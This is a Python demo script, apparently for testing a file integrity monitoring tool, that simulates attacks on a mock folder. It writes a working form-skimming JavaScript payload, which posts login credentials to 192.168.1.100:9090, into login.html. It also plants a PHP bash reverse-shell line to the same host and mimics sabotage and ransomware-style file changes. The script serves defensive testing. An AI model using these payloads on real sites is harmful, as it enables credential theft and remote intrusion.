"""
attack_simulator.py
Visual FIM – Attack Simulator (Demo / Test Tool)

This script is NOT a module of the monitoring system.
It simulates attacker actions on a controlled mock target folder for demo purposes.

Usage:
    python attack_simulator.py --target ./mock_site --action trojan
    python attack_simulator.py --target ./mock_site --action delete
    python attack_simulator.py --target ./mock_site --action drop
    python attack_simulator.py --target ./mock_site --action mass

IMPORTANT: Only run against a directory you own and control.
"""
import argparse
import os
import time
from pathlib import Path


TROJAN_PAYLOAD = """
<!-- INJECTED BY ATTACKER -->
<script>
  // Silently exfiltrate entered credentials to attacker's server.
  document.querySelector('form').addEventListener('submit', function(e) {
    var data = new FormData(e.target);
    fetch('http://192.168.1.100:9090/steal', {
      method: 'POST',
      body: JSON.stringify(Object.fromEntries(data))
    });
  });
</script>
"""


def trojan_inject(target: Path):
    """Append a malicious script to login.html."""
    login = target / "login.html"
    if not login.exists():
        # Create a minimal login page if it doesn't exist.
        login.write_text(
            "<!DOCTYPE html><html><body>"
            "<form><input name='user'><input name='pass' type='password'>"
            "<button>Login</button></form></body></html>"
        )
        print(f"[+] Created {login}")

    with login.open("a") as fh:
        fh.write(TROJAN_PAYLOAD)
    print(f"[+] Trojan payload injected into {login}")


def delete_config(target: Path):
    """Delete config.json to simulate sabotage."""
    cfg = target / "config.json"
    if not cfg.exists():
        cfg.write_text('{"db": "localhost", "secret": "abc123"}')
        print(f"[+] Created {cfg}")
    cfg.unlink()
    print(f"[-] Deleted {cfg}")


def drop_unknown(target: Path):
    """Drop an unexpected shell-like script into the directory."""
    script = target / "updater.php"
    script.write_text(
        "<?php\n"
        "// Reverse shell stub\n"
        "exec('bash -i >& /dev/tcp/192.168.1.100/4444 0>&1');\n"
        "?>\n"
    )
    print(f"[+] Unknown file dropped: {script}")


def mass_modify(target: Path):
    """Rapidly modify many files to simulate ransomware-like behaviour."""
    files = list(target.rglob("*"))
    text_files = [f for f in files if f.is_file() and f.suffix in {".html", ".js", ".json", ".txt", ".css"}]
    if not text_files:
        print("[!] No text files found to mass-modify.")
        return
    for f in text_files:
        with f.open("a") as fh:
            fh.write("\n<!-- ENCRYPTED_RANSOMWARE_MARKER -->")
        print(f"[~] Modified: {f.name}")
        time.sleep(0.05)
    print(f"[+] Mass-modified {len(text_files)} files.")


def main():
    parser = argparse.ArgumentParser(description="Visual FIM – Attack Simulator (demo tool)")
    parser.add_argument("--target", required=True, help="Path to mock target directory")
    parser.add_argument(
        "--action",
        required=True,
        choices=["trojan", "delete", "drop", "mass"],
        help="Simulated attack type",
    )
    args = parser.parse_args()

    target = Path(args.target).resolve()
    target.mkdir(parents=True, exist_ok=True)
    print(f"[*] Target: {target}")

    actions = {
        "trojan": trojan_inject,
        "delete": delete_config,
        "drop": drop_unknown,
        "mass": mass_modify,
    }
    actions[args.action](target)


if __name__ == "__main__":
    main()
